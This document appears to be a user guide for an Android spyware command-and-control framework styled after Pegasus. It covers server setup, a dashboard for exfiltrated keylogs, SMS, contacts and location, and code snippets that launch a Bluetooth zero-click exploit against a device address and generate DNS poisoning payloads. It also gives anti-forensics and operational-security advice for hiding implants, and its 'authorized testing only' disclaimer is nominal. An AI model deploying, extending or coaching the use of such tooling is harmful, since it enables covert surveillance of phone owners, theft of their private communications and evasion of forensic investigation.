# Pegasus-Class C2 Framework v2.0 - Advanced User Guide

## Overview
The Pegasus-Class C2 Framework is an advanced, authorized penetration testing tool designed for managed Android device assessments. It features a high-performance WSS-based C2 server, a zero-click infection engine, and a sophisticated management dashboard.

## 1. Installation & Setup

### Requirements
- Python 3.9+
- Linux (Ubuntu/Debian recommended)
- Android SDK (optional, for building the implant APK)
- `pip install -r requirements.txt`

### Deployment
Run the `setup.sh` script to initialize the environment:
```bash
./setup.sh
```
This script will:
1. Generate self-signed TLS certificates for secure communication.
2. Prepare the kernel exploit chain payloads.
3. Package delivery payloads (Bluetooth, Wi-Fi, etc.) in the `./delivery/` folder.
4. Attempt to build the Android implant if `gradle` is present.

## 2. Using the Dashboard

The dashboard is accessible at `http://<your-ip>:8080`.
**Credentials:** Username `admin`. The password is generated on first run and saved to `admin_pass.txt`. Check the server logs for the generated password.

### Key Features:
- **Device Management**: View real-time status of all connected implants.
- **Command Control**: Execute one-off commands like `screenshot`, `capture_photo`, or `shell`.
- **Task Scheduler**: Schedule recurring tasks (e.g., capture location every 300 seconds).
- **Command History**: Track every command sent to a device and its status.
- **Live Data Feed**: Monitor exfiltrated data (keylogs, SMS, contacts) as it arrives.

## 3. Zero-Click Delivery Engine

The `zero_click_delivery.py` script provides multiple vectors for initial infection:

### Bluetooth SDP UAF (CVE-2025-0074/0075)
Target a device by its BD_ADDR:
```python
from zero_click_delivery import BluetoothDeliveryEngine
bt = BluetoothDeliveryEngine()
bt.deliver_zero_click_bluetooth("00:11:22:33:44:55")
```

### DNS Poison Trigger
Simulate a DNS-based trigger:
```python
from zero_click_delivery import DNSPoisonTrigger
dns = DNSPoisonTrigger("target-ip")
payload = dns.generate_dns_exploit_payload()
```

## 4. Maintenance & Operational Security (OPSEC)

### Database Management
Data is stored in `implant_data.db`. It is recommended to:
- Perform daily backups of the database.
- Use `VACUUM` periodically to optimize size.

### Certificate Rotation
For long-term engagements, rotate your TLS certificates:
```bash
rm c2.key c2.crt
python3 c2_server.py --generate-exploit-chain
```

### Encryption Key
The implant encryption key is stored in `implant_key.bin`. **NEVER** share this key. If compromised, all connected implants must be replaced.

### Anti-Forensics
The implant features built-in log cleaning and self-destruct capabilities. Use the `delete_self` command to remove all traces of the implant from a target device.

---
**Disclaimer**: This framework is for AUTHORIZED penetration testing only. Unauthorized access to computer systems is illegal.
